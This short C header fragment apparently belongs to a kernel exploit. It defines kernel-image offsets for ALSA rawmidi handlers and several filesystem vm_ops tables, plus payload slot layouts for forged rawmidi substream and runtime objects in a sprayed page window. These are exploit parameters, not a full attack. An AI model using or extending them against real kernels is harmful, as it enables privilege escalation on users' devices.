#define SND_RAWMIDI_WRITE_OFF 0x00e48858ULL
#define SND_RAWMIDI_IOCTL_OFF 0x00e48c10ULL
#define EXT4_FILE_VM_OPS_OFF 0x011aca80ULL
#define F2FS_FILE_VM_OPS_OFF 0x011b9470ULL
#define GENERIC_FILE_VM_OPS_OFF 0x0119c4b0ULL
#define SHMEM_VM_OPS_OFF 0x0119cd80ULL
#define SND_RAWMIDI_WRITE (KIMAGE_TEXT_BASE + SND_RAWMIDI_WRITE_OFF)

/* payload offsets for fake rawmidi substream/runtime (must be in frag page
 * window [0xe80,0x8e80)); substreams 0x6800..0x6fff, runtimes 0x7800..0x7fff */
#define RAW_SUB_BASE 0x6800
#define RAW_RT_BASE 0x7800
#define RAW_SLOT_STRIDE 0x100
#define RAW_SLOT_COUNT 8

#endif
